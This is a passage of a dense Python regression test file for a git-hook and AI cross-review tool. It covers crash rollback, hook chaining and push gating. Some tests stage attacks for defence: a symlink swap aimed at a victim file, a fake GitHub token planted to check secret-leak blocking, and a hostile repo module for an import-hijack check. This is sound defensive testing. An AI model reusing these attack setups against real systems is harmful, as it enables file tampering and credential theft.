commit','side36.txt');x=subprocess.check_output([b,'-C',str(d),'format-patch','-1','--stdout','HEAD'],env=c);_g(b,d,c,_S21,'-q','main');(d/'main36.txt').write_text('m\n');_gac(d,c,'main commit','main36.txt');_stub(d/'.git/hooks/commit-msg','#!/bin/sh\necho CM_REJECT >&2\nexit 1\n');_stub(d/'.git/hooks/applypatch-msg','#!/bin/sh\ncm="$(git rev-parse --git-path hooks/commit-msg)"\n[ -x "$cm" ] && exec "$cm" "$@"\nexit 0\n');y=_run_t([b,'-C',str(d),_K8,'--no-ff','-m','m','side36'],c);assert y.returncode!=0 and 'CM_REJECT' in y.stderr;_run_t([b,'-C',str(d),_K8,'--abort'],c);C=subprocess.run([b,'-C',str(d),'am'],input=x,env=c,capture_output=True,text=False);assert C.returncode!=0 and b'CM_REJECT' in C.stderr

def test_r37_reg(tmp_path:Path):
 b=tmp_path;import hashlib as _hl37,sys as _sys,time as _t37
 for y in(str(REPO),str(REPO/'lib')):
  if y not in _sys.path:_sys.path.insert(0,y)
 import install as _inst37,wbmemory as _wbm37,wbverify as _wbv37;_q=_load_script('cr_r37',REPO/'bin'/_S6);_f=_load_script('wbmb_r37',REPO/'bin'/_S76);d=REAL_GIT;c=b/'h1-37';a=_ec(c);_inst_ok(a);z=b/'b1-37.git';_init_bare(z,a);p1=c/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(d,b,a,'init','-q','-b','main',str(p1));_setup_repo_cfg(p1,z,a);(p1/_E7).write_text('1\n');_gac(p1,a,'init','.');(p1/'.git/hooks/sib_dir').mkdir(parents=True,exist_ok=True);(p1/'.git/hooks/sib_dir/keep.txt').write_text(_M8);(p1/'.git/hooks/conc.txt').write_text('USER_V1\n');_stub(p1/_S40,f"""#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\nd=$(dirname "$0")\nrm -f "$d/sib_dir"\necho USER_CONC_EDIT > {str(p1/'.git/hooks/conc.txt')!r}\necho HOOK_STAGED > "$d/.c.tmp"\nexit 1\n""");assert _rc0([_lbin(c,_S7),_S38,_S30,str(p1),_S16],a);assert _run_t([d,'-C',str(p1),'push',_S34,'main'],dict(a,REVIEW_SKIP='t')).returncode!=0;assert(p1/'.git/hooks/sib_dir/keep.txt').is_file()and(p1/'.git/hooks/conc.txt').read_text() =='USER_CONC_EDIT\n';f=b/'h2-37';n=dict(_ec(f),WB_INSTALL_TX_ID='tx37');g=f/'code/p2';g.parent.mkdir(parents=True,exist_ok=True);_g(d,b,n,'init','-q','-b','main',str(g));_stub(g/_S25,_S12);assert _run_t([str(REPO/_S5)],n).returncode==0;(g/_S65).write_text('lk\n');assert _run_t([str(REPO/_S5),_A4],dict(n,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;o=f/_S18;assert o.is_file();assert _run_t([str(REPO/_S5),_S20],_ec(f)).returncode!=0 and o.is_file()and(f/_S54).is_file();(g/_S65).unlink();assert _run_t([str(REPO/_S5),_A4],_ec(f)).returncode!=0 and(not o.exists());h=b/'h-crash37';_n=_ec(h);(h/_Q0).mkdir(parents=True);(h/_C7).write_text('# Pre-crash user notes\n');_s=_run_c([_E8,'-c',f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;(os.environ.update({{'WB_SKIP_VAULT_SEED':'1'}}));install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda _d:(os._exit(99) if str(_d).endswith('AGENTS.md') else None))"],_n);assert _s.returncode==99 and(h/_S18).is_file();assert _run_t([str(REPO/_S5),_A4],_n).returncode!=0;assert(h/_C7).read_text() =='# Pre-crash user notes\n';i=b/'shared-ext-hd';i.mkdir();_stub(i/_S3,_S12);j=b/'ps1';k=b/'ps2'
 for p in(j,k):_g(d,b,a,'init','-q','-b','main',str(p));_g(d,p,a,_S31,_S37,_S2,str(i));assert _rc0([_lbin(c,_S7),_S38,_S30,str(p)],a)
 assert _rc0([_lbin(c,_S7),_S20,_S30,str(j)],a);assert _wbv37._is_active_managed_pre_push(i/_S3);assert _rc0([_lbin(c,_S7),_S20,_S30,str(k)],a);assert not _wbv37._is_our_managed_hook(i/_S3);assert _q._is_substantive_valid_outcome('Verdict: ISSUES\n### Blocker\n')is False;assert _rc0([_lbin(c,_S7),_S20,_S30,str(p1)],a);(p1/_S40).unlink();_push_seed(p1,a,'main');l=_lbin(c,_S6);(p1/_E7).write_text('2\n');_gac(p1,a,'c2',_E7);_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n'\n");assert _rc0([l,_S9,_A0,_S32,'code',_S33,'g',_S30,str(p1),_S35,_S1,_S73,'1'],a);m=b/'n37.md';m.write_text('codex:F1: Fixed.\n');_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([l,_S9,_A0,_S32,'code',_S33,'g',_S30,str(p1),_S35,_S1,_S73,'2',_S84,str(m)],a);assert _run_t([d,'-C',str(p1),'push',_S34,'main'],a).returncode!=0;_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** real at a.txt:1\\n'\n");assert _rc0([l,_S9,_A0,_S32,'code',_S33,'g',_S30,str(p1),_S35,_S1,_S73,'1'],a);_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([l,_S9,_A0,_S32,'code',_S33,'g',_S30,str(p1),_S35,_S1,_S73,'2',_S84,str(m)],a);(p1/_E7).write_text('3\n');_gac(p1,a,'c3',_E7);assert _rc0([l,_S9,_A0,_S32,'code',_S33,'g',_S30,str(p1),_S35,_S1,_S73,'2',_S84,str(m)],a);assert _run_t([d,'-C',str(p1),'push',_S34,'main'],a).returncode!=0;q=b/'t37';q.mkdir();e=q/'exec-lab';e.mkdir();_stub(e/_J1,_P2);s=b/'v-override37';t=dict(a,VAULT_DIR=str(s),WB_TMP_DIR=str(q),WB_DEEP_LAB_MIN_BYTES='1');assert _rc0([_lbin(c,_S14),str(e),str(s/'Plans/2026-12-27-exec-lab')],t);_k=s/'Plans/2026-12-27-exec-lab/run.sh';assert os.access(_k,os.X_OK);_x=_run_t([_lbin(c,_S27),_G4],t);assert 'exec-lab' not in _x.stdout;os.chmod(_k,420);_p=_run_t([_lbin(c,_S27),_G4],t);assert 'exec-lab' in _p.stdout;_y=_hl37.sha256((p1/_E7).read_bytes()).hexdigest();(p1/'dup_glb_manifest.json').write_text('{"assets":[{"path":"missing.bin","sha256":"'+'0'*64+'"}],"assets":[{"path":"a.txt","sha256":"'+_y+'"}]}');_gac(p1,a,'dup','dup_glb_manifest.json');assert _wbv37.verify_committed_tree_manifests(str(p1),rev='HEAD',verify_hashes=True)['ok']is False;r=b/'slow-probe.pid';_i=b/'slow-fac';_stub(_i,f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(r)!r}\nexit 0\n');_run_t([_lbin(c,_S27)],dict(a,FACTORIO_BIN=str(_i),WB_STATUS_BUDGET_MS='200'));assert r.is_file()
 for A in(int(x)for x in r.read_text().split()if x.isdigit()):
  _t37.sleep(0.05);u=True
  try:
   os.kill(A,0)
   if ') Z ' in Path(f'/proc/{A}/stat').read_text():u=False
  except(ProcessLookupError,FileNotFoundError):u=False
  assert not u
 v=b/'victim.txt';v.write_text('SAFE\n');w=b/'md37';w.mkdir(mode=448);(w/f'.note.md.{os.getpid()}.tmp').symlink_to(v);_f._atomic_write_md(w/'note.md','---\nname: n\n---\nhi\n');assert v.read_text() =='SAFE\n'

def test_r38_reg(tmp_path):
 c=tmp_path;import hashlib as _hl38,sys as _sys,time as _t38
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import wbconf as _wbc38,wbverify as _wbv38;f=REAL_GIT;d=c/'h1-38';i=_ec(d);(d/_Q0).mkdir(parents=True);(d/_C7).write_text('# Pre-crash GEMINI\n');(d/_S45).write_text('[user]\n\tname = U\n\temail = u@e.com\n');h=d/'code/p-pres';h.parent.mkdir(parents=True,exist_ok=True);_g(f,c,i,'init','-q','-b','main',str(h));_stub(h/_S25,_S12);w=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbverify;orig=wbverify.install_global_git_hooks;wbverify.install_global_git_hooks=lambda *a,**kw:os._exit(98);install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";n=_run_c([_E8,'-c',w],i);assert n.returncode==98;assert _run_t([f,'-C',str(h),_S31,_S37,_A3,_S2],i).returncode==0;(d/_S45).write_text('[user]\n\tname = U\n\temail = u@e.com\n[alias]\n\tst = status\n');(d/_A1).mkdir(parents=True,exist_ok=True);(d/'vault/Open Threads.md').write_text('# User created post-crash thread!\n');assert _run_t([str(REPO/_S5),_A4],i).returncode!=0;assert(d/_C7).read_text()=='# Pre-crash GEMINI\n';assert 'st = status' in(d/_S45).read_text();assert(d/'vault/Open Threads.md').read_text()=='# User created post-crash thread!\n';assert _run_t([f,'-C',str(h),_S31,_S37,_A3,_S2],i).returncode!=0;assert not(h/_S40).exists()and(not(d/_S54).exists());e=c/'h2-38';b=_ec(e);_inst_ok(b);m=e/_E5;m.mkdir(parents=True,exist_ok=True);(m/_B4).write_text(json.dumps({'ts':_t38.time(),'home':str(e.resolve()),'repo_real':str((c/'other-checkout').resolve()),'tx_id':'foreign-rb',_P5:True,'snapshot':{},'post_snapshot':None,'journal':{}}));assert _run_t([str(REPO/_S5),_S20],b).returncode!=0 and(m/_B4).is_file();(m/_B4).unlink();u=c/'bwt38.git';_init_bare(u,b);a=e/'code/pm38';a.parent.mkdir(parents=True,exist_ok=True);_g(f,c,b,'init','-q','-b','main',str(a));_setup_repo_cfg(a,u,b);(a/_E7).write_text('1\n');_gac(a,b,'init','.');_push_seed(a,b,'main');_g(f,a,b,_S31,_S62,'true');j=c/'wt1-38';k=c/'wt2-38';l=c/'sh-wt-hd38';l.mkdir();_stub(l/_S3,_S12)
 for g,y in((j,'br1'),(k,'br2')):_g(f,a,b,_S58,'add','-q','-b',y,str(g),'main');_g(f,g,b,_S31,_S98,_S2,str(l));assert _rc0([_lbin(e,_S7),_S38,_S30,str(g)],b)
 assert _rc0([_lbin(e,_S7),_S20,_S30,str(j)],b);assert _wbv38._is_active_managed_pre_push(l/_S3);assert _rc0([_lbin(e,_S7),_S20,_S30,str(k)],b);assert not _wbv38._is_our_managed_hook(l/_S3);o=_lbin(e,_S6);(a/_E7).write_text('2\n');_gac(a,b,'c2',_E7);_stub(e/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix a.txt:1\\n'\n");assert _rc0([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1,_S73,'1'],b);p=c/'n38.md';p.write_text('codex:F1: Fixed.\n');_stub(e/_S57,"#!/bin/sh\ncat >/dev/null\nsleep 0.2\nprintf 'Verdict: ISSUES\\n- **Minor:** nit\\n'\n");z=subprocess.Popen([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1,_S73,'2',_S84,str(p)],env=dict(b,CLAUDE_SESSION_ID='sa'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);_t=subprocess.Popen([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1,_S73,'2',_S84,str(p)],env=dict(b,CLAUDE_SESSION_ID='sb'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert z.wait(timeout=15)==0 and _t.wait(timeout=15)==0;st_cr=e/'.local/share/factorio-workbench/state/cross-review';_l=sum((1 for nm in('sa.json','sb.json')if json.loads((st_cr/nm).read_text()).get('authorizes_push')is True));assert _l==1;assert _rc0([f,'-C',str(a),'push',_S34,'main'],b);(a/_J1).write_text('#!/bin/sh\necho hi\n');os.chmod(a/_J1,420);_q=_hl38.sha256((a/_J1).read_bytes()).hexdigest();(a/_S55).write_text(json.dumps({'files':[_J1],_A5:[{'path':_J1,_Q5:_q,'bytes':len((a/_J1).read_bytes()),'executable':True}]}));_gac(a,b,'bad exec mode',_J1,_S55);assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True)['ok']is False;os.chmod(a/_J1,493);_gac(a,b,'fix exec mode',_J1);assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is True;os.chmod(a/_J1,420);assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is False
 r = c / "orphan38.pids"
 v = c / "slow38"
 _stub(v, f"#!/bin/sh\nsleep 30 &\ncpid=$!\necho \"$$ $cpid\" > {str(r)!r}\nexit 0\n")
 # Exercise the short probe deadline without spending it on Python imports.
 # Explicit argv starts the clock inside main. Keep the subprocess boundary.
 invoke = "import runpy, sys; sys.exit(runpy.run_path(sys.argv[1])[\"main\"]([]))"
 result = _run_t(
  [_sys.executable, "-c", invoke, _lbin(e, _S27)],
  dict(b, FACTORIO_BIN=str(v), WB_STATUS_BUDGET_MS="35"),
  timeout=10,
 )
 assert result.returncode == 0, result.stderr
 assert r.is_file(), result.stdout
 pids = [int(pid) for pid in r.read_text().split()]
 assert len(pids) == 2 and len(set(pids)) == 2 and min(pids) > 0
 for A in pids:
  _t38.sleep(0.05);q=True
  try:
   os.kill(A,0)
   if ') Z ' in Path(f'/proc/{A}/stat').read_text():q=False
  except(ProcessLookupError,FileNotFoundError):q=False
  assert not q
 s=c/'j38';s.mkdir();_wbc38.atomic_write_json(s/'a.json',{'ok':True});assert not list(s.glob('*.tmp'))

def test_r39_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl39,shutil as _sh39,sys as _sys,time as _t39
 for U in(str(REPO),str(REPO/'lib')):
  if U not in _sys.path:_sys.path.insert(0,U)
 import wbclean as _wbcl39,wbconf as _wbc39,wbverify as _wbv39;z=_load_script('arch_r39',REPO/'bin'/_S14);k=_load_script('cr_r39',REPO/'bin'/_S6);a=REAL_GIT
 for j,v in((1,'after_old_move'), (2,'after_old_gone')):
  T=tp/f'h-disp-{j}';_e=_ec(T);e=T/_S68;e.mkdir(parents=True);W=f'KEEP_{j}\n'.encode();(e/_S53).write_bytes(W);X=T/_S47;X.parent.mkdir(parents=True,exist_ok=True);X.write_text(json.dumps({_Q4:[str(e)],_T3:{str(e):{_S53:_hl39.sha256(W).hexdigest()}}}));N=f"import os,shutil,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d).endswith('.old') and 'cross-review' in str(d):\n  if {v!r}=='after_old_gone': shutil.rmtree(d)\n  os._exit(91)\nos.replace=_hr;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";_f=_run_c([_E8,'-c',N],_e);assert _f.returncode==91;assert _run_t([str(REPO/_S5),_A4],_e).returncode!=0;assert e.is_dir()and(e/_S53).read_text() ==f'KEEP_{j}\n';assert not list((T/_S83).glob('*.old'))
 n=tp/'h-disp-unmg';Y=_ec(n);i=n/'.local/bin/wb-run';i.mkdir(parents=True);(i/_M4).write_text('KEEP_BIN\n');assert _run_t([str(REPO/_S5)],Y).returncode!=0 and(i/_M4).read_text()=='KEEP_BIN\n';O=tp/'h-gh2';O.mkdir(parents=True,exist_ok=True);_a=_ec(O);c=tp/'ext-gh2';c.mkdir();_stub(c/_S3,'#!/bin/sh\necho USER_GLOBAL_EXT_OK\n');(O/_S45).write_text(f'[user]\n\tname = U\n\temail = u@e.com\n[core]\n\thooksPath = {c}\n');B=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr2(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d)=={str(c/'pre-push')!r}: os._exit(92)\nos.replace=_hr2;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";_b=_run_c([_E8,'-c',B],_a);assert _b.returncode==92;assert _wbv39._is_our_managed_pre_push_wrapper(c/_S3);assert _run_t([str(REPO/_S5),_A4],_a).returncode!=0;assert 'USER_GLOBAL_EXT_OK' in(c/_S3).read_text()and(not(c/_S8).exists())and(not(O/_S54).exists());o=tp/'h-wal3';C=_ec(o);(o/_Q0).mkdir(parents=True);(o/_C7).write_text('# Pre-WAL3\n');D=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda p:(os._exit(93) if str(p).endswith('AGENTS.md') else None))";assert _run_c([_E8,'-c',D],C).returncode==93;_c=o/_E5;p=_c/'journal.jsonl';b=_c/_B4;h=p.read_bytes();l=b.read_bytes();p.write_bytes(b'{BAD_INTERIOR_JSON}\n'+h)
 for ac in([_A4], [], [_S20]):assert _run_t([str(REPO/_S5), *ac],C).returncode!=0;assert b.is_file()and p.is_file()
 ad=_wbcl39.clean_dev_caches(home_dir=o,tmp_dir=tp/'t3',now=_t39.time() +9999);assert b.is_file()and p.is_file();p.write_bytes(h+b'{"op":"post","path":"/torn');assert _run_t([str(REPO/_S5),_A4],C).returncode!=0;assert(o/_C7).read_text() =='# Pre-WAL3\n' and(not b.exists());b.write_text('{corrupt-pending-json');_wbcl39.clean_dev_caches(home_dir=o,tmp_dir=tp/'t3',now=_t39.time() +9999);assert b.is_file()and _run_t([str(REPO/_S5),_A4],C).returncode!=0 and b.is_file()
 if os.geteuid() !=0:
  b.write_bytes(l);os.chmod(b,0)
  try:
   _wbcl39.clean_dev_caches(home_dir=o,tmp_dir=tp/'t3',now=_t39.time() +9999);assert b.is_file()and _run_t([str(REPO/_S5),_A4],C).returncode!=0 and b.is_file()
  finally:os.chmod(b,384)
 review = k
 b.unlink()
 recovery_home = tmp_path / "h-m2"
 recovery_env = _ec(recovery_home)
 repo = recovery_home / "code/pm2"
 repo.parent.mkdir(parents=True, exist_ok=True)
 _g(REAL_GIT, tmp_path, recovery_env, "init", "-q", "-b", "main", str(repo))
 _stub(repo / ".git/hooks/push-to-checkout", "#!/bin/sh\nexit 0\n")
 simulate_crash = f"""
import os
import sys

sys.path.insert(0, {str(REPO)!r})
import install
import wbconf

original_write = wbconf.atomic_write_json


def crash_before_metadata(path, *args, **kwargs):
    if str(path).endswith(".wb-preserved-hookspath.json"):
        os._exit(94)
    return original_write(path, *args, **kwargs)


wbconf.atomic_write_json = crash_before_metadata
install.run_install_with_rollback(install.argparse.Namespace(
    action="install", symlink=False, systemd=False, harnesses=None,
    dry_run=False, check_after=False, tx_id="", read_only=False,
))
"""
 assert _run_c(["python3", "-c", simulate_crash], recovery_env).returncode == 94
 assert (
     _run_t(
         [REAL_GIT, "-C", str(repo), "config", "--local", "--get", "core.hooksPath"], recovery_env
     ).returncode
     == 0
 )
 assert not (repo / ".git/hooks/.wb-preserved-hookspath.json").exists()
 assert _run_t([str(REPO / "install.sh"), "check"], recovery_env).returncode != 0
 assert (
     _run_t(
         [REAL_GIT, "-C", str(repo), "config", "--local", "--get", "core.hooksPath"], recovery_env
     ).returncode
     != 0
 )
 assert (
     not (repo / ".git/hooks/pre-push").exists() and (repo / ".git/hooks/push-to-checkout").is_file()
 )
 hs = tmp_path / "h-sh39"
 es = _ec(hs)
 _inst_ok(es)
 origin = tmp_path / "bs39.git"
 _init_bare(origin, es)
 ps = hs / "code/ps39"
 ps.parent.mkdir(parents=True, exist_ok=True)
 _g(REAL_GIT, tmp_path, es, "init", "-q", "-b", "main", str(ps))
 _setup_repo_cfg(ps, origin, es)
 (ps / "a.rs").write_text("pub fn f()->i32{1}\n")
 _gac(ps, es, "init", ".")
 (ps / ".git/hooks/state.txt").write_text("STALE_V0\n")
 _stub(
     ps / ".git/hooks/pre-push",
     '#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 13\nd=$(dirname "$0")\necho ATOMIC_V2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n',
 )
 assert _rc0(
     [_lbin(hs, "wb-git-pre-push"), "install", "--repo", str(ps), "--preserve-local-hooks"], es
 )
 assert _rc0(
     [REAL_GIT, "-C", str(ps), "push", "-u", "origin", "main"], dict(es, REVIEW_SKIP="seed")
 )
 assert (ps / ".git/hooks/state.txt").read_text() == "ATOMIC_V2\n"
 glb = b"glTF\x02\x00\x00\x00" + b"\x00" * (3 * 1024 * 1024)
 (ps / "asset.glb").write_bytes(glb)
 (ps / "a.rs").write_text("pub fn f()->i32{2}\n")
 _gac(ps, es, "glb+rs", "asset.glb", "a.rs")
 blob_oid = (
     subprocess.check_output([REAL_GIT, "-C", str(ps), "rev-parse", "HEAD:asset.glb"], env=es)
     .decode()
     .strip()
 )
 status = {}
 classification = review._classify_textual_blobs_batch(
     str(ps),
     [blob_oid],
     {"PATH": es["PATH"], "GIT_NO_REPLACE_OBJECTS": "1"},
     _status_out=status,
     max_inline_blob_bytes=65536,
 )
 assert classification.get(blob_oid) is False and status.get("bytes_read", 999999) <= 65536
 missing_status = {}
 missing_result = review._classify_textual_blobs_batch(
     str(ps),
     [blob_oid],
     {"PATH": "", "GIT_NO_REPLACE_OBJECTS": "1"},
     _status_out=missing_status,
 )
 assert missing_status.get("complete") is False and blob_oid not in missing_result
 _h, _i, _j, _k, _l, tree_oid = review.read_diff_detailed(
     str(ps), "origin/main...HEAD", allow_tree_bind=True
 )
 assert len(tree_oid) >= 40
 slow_bin = tmp_path / "orca-slow-bin"
 pid_file = tmp_path / "orca-nested.pids"
 _stub(slow_bin / "orca", f"""#!/bin/sh
if [ "$1" = "--help" ]; then
    echo "orca worktree agent-context"
    exit 0
fi
sleep 30 &
echo "$$ $!" > {str(pid_file)!r}
sleep 30
""")
 invoke = "import runpy, sys\nsys.exit(runpy.run_path(sys.argv[1])['main']([]))"
 _run_t(
     [sys.executable, "-c", invoke, _lbin(hs, "wb-status")],
     dict(es, PATH=f"{slow_bin}:{es['PATH']}", WB_STATUS_BUDGET_MS="95"),
 )
 assert pid_file.is_file()
 for op in (int(x) for x in pid_file.read_text().split() if x.isdigit()):
  _t39.sleep(0.05);ab=True
  try:
   os.kill(op,0)
   if ') Z ' in Path(f'/proc/{op}/stat').read_text():ab=False
  except(ProcessLookupError,FileNotFoundError):ab=False
  assert not ab
 J=tp/'lab5';J.mkdir();_stub(J/'tool.sh','#!/bin/sh\necho hi\n');V=hs/'vault/Plans/2026-12-27-lab5';st5=tp/'st5'
 def _strip_stage_exec():
  for sd in Path(st5/_A8).glob('*.wb-stage-*'):
   if(sd/'tool.sh').is_file():os.chmod(sd/'tool.sh',420)
 Q=os.environ.copy();os.environ.update({'HOME':str(hs),_S11:str(hs/_A1),_S0:str(st5)})
 try:
  assert z.main([str(J),str(V)],_before_publish_hook=_strip_stage_exec) ==2 and(not V.exists())
 finally:os.environ.clear();os.environ.update(Q)
 K=tp/'tm1';K.mkdir();Z=K/'strict-lab';Z.mkdir();_stub(Z/'go.sh',_P2);y=dict(es,WB_TMP_DIR=str(K),WB_DEEP_LAB_MIN_BYTES='1');r=hs/'vault/Plans/2026-12-27-strict-lab';assert _rc0([_lbin(hs,_S14),str(Z),str(r)],y);L=r/_S55;s=json.loads(L.read_text());s[_A5][0]['executable'] ='yes';L.write_text(json.dumps(s));assert 'strict-lab' in _run_t([_lbin(hs,_S27),_G4],y).stdout;_g(a,ps,es,_S31,_S62,'true');M=tp/'w7a';g=tp/'ps-oth7';A=tp/'sh7';A.mkdir();_stub(A/_S3,'#!/bin/sh\necho ORIG7\n');_g(a,ps,es,_S58,'add','-q','-b','b7a',str(M),'main');_g(a,M,es,_S31,_S98,_S2,str(A));assert _rc0([_lbin(hs,_S7),_S38,_S30,str(M)],es);_g(a,tp,es,'init','-q','-b','main',str(g));_g(a,g,es,_S31,_S37,_S2,str(A));assert _rc0([_lbin(hs,_S7),_S38,_S30,str(g)],es);R=Path((M/'.git').read_text().split('gitdir:',1)[1].strip());d=tp/'ps-oth7-offline';_sh39.rmtree(M);_sh39.rmtree(R);os.rename(g,d);S=os.environ.copy();os.environ.update({'HOME':str(hs),_S0:str(hs/_S10)})
 try:
  t=False
  try:
   _wbv39.uninstall_tracked_repo_hooks(cfg={_R0:str(hs/'code')})
  except RuntimeError:t=True
  assert t and _wbv39._is_active_managed_pre_push(A/_S3);os.rename(d,g);_wbv39.uninstall_tracked_repo_hooks(cfg={_R0:str(hs/'code')});assert 'ORIG7' in(A/_S3).read_text()
 finally:os.environ.clear();os.environ.update(S)

def test_r40_reg(tmp_path:Path):
 e=tmp_path;import shutil as _sh40,sys as _sys,time as _t40
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import install as _inst40,wbverify as _wbv40;_z=_load_script('arch_r40',REPO/'bin'/_S14);u=_load_script('cr_r40',REPO/'bin'/_S6);k=_load_script('wbr_r40',REPO/'bin'/_S66);wbs_mod=_load_script('wbs_r40',REPO/'bin'/_S27);d=REAL_GIT;c=e/'h1-40';b=_ec(c);_inst_ok(b);m=c/_S64;assert _run_t([d,_S31,_S92,str(c/_S45),_A3,_S2],b).stdout.strip() ==str(m)
 for _q in({'WB_SIMULATE_INSTALL_FAIL':'mid'}, {_F6:'1'}):assert _run_t([str(REPO/_S5),_S70],dict(b, **_q)).returncode!=0;assert _run_t([d,_S31,_S92,str(c/_S45),_A3,_S2],b).stdout.strip() ==str(m);assert _wbv40._is_active_managed_pre_push(m/_S3)
 g=_lbin(c,_S6);A=e/'cdx-ran.log';B=e/'agy-ran.log';_stub(c/_S57,f'#!/bin/sh\necho 1 >> {str(A)!r}\ncat >/dev/null\necho "Verdict: OK"\n');_stub(c/'.local/bin/agy',f'#!/bin/sh\necho 1 >> {str(B)!r}\ncat >/dev/null\necho \'{{"event":"result","result":{{"status":"SUCCESS","response":"Verdict: OK"}}}}\'\n');r='ghp_'+ ('S'*32);n=e/'clean40.md';n.write_text('# Clean\n');v=e/f'doc-{r}.md';v.write_text('# Clean body\n');w=e/f'notes-{r}.md';w.write_text('Clean notes.\n');assert _run_t([g,_S32,'plan',_S33,f'ship {r}',_S92,str(n)],b).returncode==3;assert _run_t([g,_S32,'plan',_S33,'ship',_S92,str(v)],b).returncode==3;assert _run_t([g,_S32,'plan',_S33,'ship',_S92,str(n),_S73,'2',_S84,str(w)],b).returncode==3;h=e/'b40.git';_init_bare(h,b);a=c/'code/p40';a.parent.mkdir(parents=True,exist_ok=True);_g(d,e,b,'init','-q','-b','main',str(a));_setup_repo_cfg(a,h,b);(a/'a.rs').write_text('pub fn a(){}\n');_gac(a,b,'init','.');_push_seed(a,b,'main');_g(d,a,b,_S21,'-q','-b',f'feat/{r}','main');(a/'a.rs').write_text('pub fn a2(){}\n');_gac(a,b,'c2','a.rs');assert _run_t([g,_S32,'code',_S33,'ship',_S30,str(a),_S35,f'main...feat/{r}'],b).returncode==3;assert not A.exists()and not B.exists();_g(d,a,b,_S21,'-q','main');l=e/'ext-py-hd40';l.mkdir();(l/'hook_helper40.py').write_text('VAL = "TRUSTED"\n');(a/'only_in_repo_evil40.py').write_text('raise RuntimeError("IMPORTED_REPO_CHECKOUT_MODULE")\n');_stub(l/_S3,'#!/usr/bin/env python3\nimport os, sys, hook_helper40\nassert os.path.basename(sys.argv[0]) == "pre-push"\ntry:\n import only_in_repo_evil40\n sys.exit(44)\nexcept ModuleNotFoundError:\n sys.exit(0)\n');_g(d,a,b,_S31,_S37,_S2,str(l));assert _rc0([_lbin(c,_S7),_S38,_S30,str(a)],b);assert _rc0([d,'-C',str(a),'push',_S34,'main'],dict(b,REVIEW_SKIP='py-syspath'));_g(d,a,b,_S21,'-q','-b','sec-hist40','main');_g(d,a,b,_S31,'diff.noprefix','true');(a/_S91).write_text('secret.txt -diff\n');(a/'secret.txt').write_text(f'token={r}\n');_gac(a,b,'add sec',_S91,'secret.txt');(a/'secret.txt').write_text('redacted\n');_gac(a,b,'rm sec','secret.txt');assert _run_t([g,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1],b).returncode==3;assert u._is_test_only_relpath('tests/test_unit.py')is True
 for _l in('test_prod_daemon.py','src/test_engine.rs','tests/build.rs','tests/deploy.sh','tests/helper.py'):assert u._is_test_only_relpath(_l)is False
 _g(d,a,b,_S21,'-q','main');_g(d,a,b,_S31,_S37,_S89,_S2);_stub(a/_S40,_S12);assert _rc0([_lbin(c,_S7),_S38,_S30,str(a),_S16],b);x=a/'.git/hooks/pre-push.wb-chained';os.chmod(x,0o644);assert _run_t([_lbin(c,_S7),_S20,_S30,str(a)],b).returncode!=0;assert _run_t([d,'-C',str(a),_S31,_S37,_A3,_S2],b).returncode==0;assert _wbv40._is_active_managed_pre_push(a/_S40);os.chmod(x,0o755);assert _rc0([_lbin(c,_S7),_S20,_S30,str(a)],b);assert _run_t([d,'-C',str(a),_S31,_S37,_A3,_S2],b).returncode!=0
 for step_stop in('after_mark_completed','after_wal_unlink'):
  f=e/f'tx-{step_stop}';f.mkdir(parents=True,mode=0o700);(f/_B4).write_text(json.dumps({'ts':_t40.time(),'home':str(c.resolve()),'tx_id':'t',_P5:True,'snapshot': {'managed': []},'journal': {}}));(f/'journal.jsonl').write_text('{"op":"seed","path":"/tmp/x","sha256":"00"}\n');y=False
